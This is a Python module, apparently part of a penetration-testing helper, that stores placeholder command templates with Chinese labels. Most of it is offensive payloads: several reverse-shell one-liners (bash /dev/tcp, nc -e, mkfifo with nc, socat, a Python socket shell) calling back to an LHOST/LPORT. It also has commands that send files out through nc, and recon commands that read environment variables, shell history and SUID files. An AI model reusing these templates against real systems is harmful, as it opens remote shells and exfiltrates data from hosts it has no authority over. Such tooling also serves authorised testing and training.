"""Command skeleton templates. No real hosts, credentials, or target data."""

from __future__ import annotations

import re
from dataclasses import dataclass

PLACEHOLDERS = ("LHOST", "LPORT", "FILE", "CMD", "USER", "HOST")
PLACEHOLDER_RE = re.compile(r"\{([A-Z][A-Z0-9_]*)\}")

TEMPLATE_CATEGORY_ORDER = ["反向 Shell", "文件读取", "文件传输", "信息收集", "执行与探测"]


@dataclass(frozen=True)
class CommandTemplate:
    id: str
    name: str
    category: str
    command: str
    description: str = ""

    @property
    def placeholders(self) -> tuple[str, ...]:
        return tuple(PLACEHOLDER_RE.findall(self.command))


def _t(id: str, name: str, category: str, command: str, description: str = "") -> CommandTemplate:
    template = CommandTemplate(id, name, category, command, description)
    unknown = [item for item in template.placeholders if item not in PLACEHOLDERS]
    if unknown:
        raise ValueError(f"template {id!r} uses unknown placeholders: {unknown}")
    return template


TEMPLATES: list[CommandTemplate] = [
    # 反向 Shell
    _t("rev_bash_tcp", "bash /dev/tcp", "反向 Shell",
       "bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1",
       "Bash 内置 /dev/tcp 反向 Shell 骨架。"),
    _t("rev_bash_c_tcp", "bash -c /dev/tcp", "反向 Shell",
       "bash -c 'bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1'",
       "多一层 bash -c 的反向 Shell 骨架。"),
    _t("rev_nc_e", "nc -e", "反向 Shell",
       "nc -e /bin/bash {LHOST} {LPORT}",
       "仅适用于支持 -e 的 netcat 变体。"),
    _t("rev_fifo_nc", "FIFO + nc", "反向 Shell",
       "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {LHOST} {LPORT} >/tmp/f",
       "无 -e 的 netcat 反向 Shell 骨架。"),
    _t("rev_socat", "socat exec", "反向 Shell",
       "socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:{LHOST}:{LPORT}",
       "socat 交互式 Shell 骨架。"),
    _t("rev_python3", "python3 反向 Shell", "反向 Shell",
       "python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{LHOST}\",{LPORT}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'",
       "Python 3 反向 Shell 骨架，仅用于授权环境。"),
    # 文件读取
    _t("read_cat", "cat", "文件读取", "cat {FILE}", "读取整个文件。"),
    _t("read_head", "head", "文件读取", "head -n 50 {FILE}", "读取前 50 行。"),
    _t("read_tail", "tail", "文件读取", "tail -n 50 {FILE}", "读取后 50 行。"),
    _t("read_less", "less", "文件读取", "less {FILE}", "分页查看文件。"),
    _t("read_base64", "base64", "文件读取", "base64 {FILE}", "Base64 输出文件内容。"),
    _t("read_xxd_head", "xxd | head", "文件读取", "xxd {FILE} | head", "十六进制查看文件开头。"),
    # 文件传输
    _t("xfer_curl_get", "curl 下载", "文件传输",
       "curl -s http://{LHOST}:{LPORT}/{FILE} -o /tmp/{FILE}", "HTTP 下载文件骨架。"),
    _t("xfer_wget_get", "wget 下载", "文件传输",
       "wget -q http://{LHOST}:{LPORT}/{FILE} -O /tmp/{FILE}", "HTTP 下载文件骨架。"),
    _t("xfer_nc_send", "nc 上传", "文件传输",
       "nc {LHOST} {LPORT} < {FILE}", "把文件内容通过 nc 发送。"),
    _t("xfer_b64_nc", "base64 | nc", "文件传输",
       "base64 {FILE} | nc {LHOST} {LPORT}", "Base64 编码后经 nc 发送。"),
    # 信息收集
    _t("info_whoami", "whoami", "信息收集", "whoami", "当前用户。"),
    _t("info_id", "id", "信息收集", "id", "用户与组 ID。"),
    _t("info_uname", "uname -a", "信息收集", "uname -a", "内核与架构信息。"),
    _t("info_hostname", "hostname", "信息收集", "hostname", "主机名。"),
    _t("info_ip_addr", "ip addr", "信息收集", "ip addr", "网络接口地址（iproute2）。"),
    _t("info_ifconfig", "ifconfig", "信息收集", "ifconfig", "传统网络接口信息。"),
    _t("info_os_release", "os-release", "信息收集", "cat /etc/os-release", "发行版信息。"),
    _t("info_env", "env", "信息收集", "env", "环境变量。"),
    _t("info_ps_aux", "ps aux", "信息收集", "ps aux", "进程列表。"),
    _t("info_netstat", "netstat -antp", "信息收集", "netstat -antp", "TCP 监听与连接。"),
    _t("info_ss", "ss -antp", "信息收集", "ss -antp", "套接字统计（iproute2）。"),
    _t("info_ls_home", "ls /home", "信息收集", "ls -la /home", "家目录列表。"),
    _t("info_suid", "SUID 文件", "信息收集",
       "find / -perm -4000 -type f 2>/dev/null", "查找 SUID 文件（可能较慢）。"),
    _t("info_crontab", "crontab 文件", "信息收集", "cat /etc/crontab", "系统 crontab。"),
    _t("info_history", "history", "信息收集", "history", "当前 Shell 历史。"),
    _t("info_getent_user", "getent passwd", "信息收集",
       "getent passwd {USER}", "查询指定用户。"),
    _t("info_ping", "ping", "信息收集", "ping -c 3 {HOST}", "三次 ICMP 探测（需权限）。"),
    # 执行与探测
    _t("exec_cmd", "执行命令", "执行与探测", "{CMD}", "直接执行一条测试命令。"),
    _t("exec_which", "which", "执行与探测", "which {CMD}", "查看命令所在路径。"),
    _t("exec_command_v", "command -v", "执行与探测", "command -v {CMD}", "POSIX 命令查找。"),
    _t("exec_timeout", "timeout", "执行与探测", "timeout 5 {CMD}", "限时执行命令。"),
    _t("exec_echo_bash", "echo | bash", "执行与探测", "echo {CMD} | bash", "通过标准输入执行。"),
]

TEMPLATE_BY_ID = {template.id: template for template in TEMPLATES}


def templates_by_category() -> dict[str, list[CommandTemplate]]:
    grouped: dict[str, list[CommandTemplate]] = {name: [] for name in TEMPLATE_CATEGORY_ORDER}
    for template in TEMPLATES:
        grouped.setdefault(template.category, []).append(template)
    return grouped
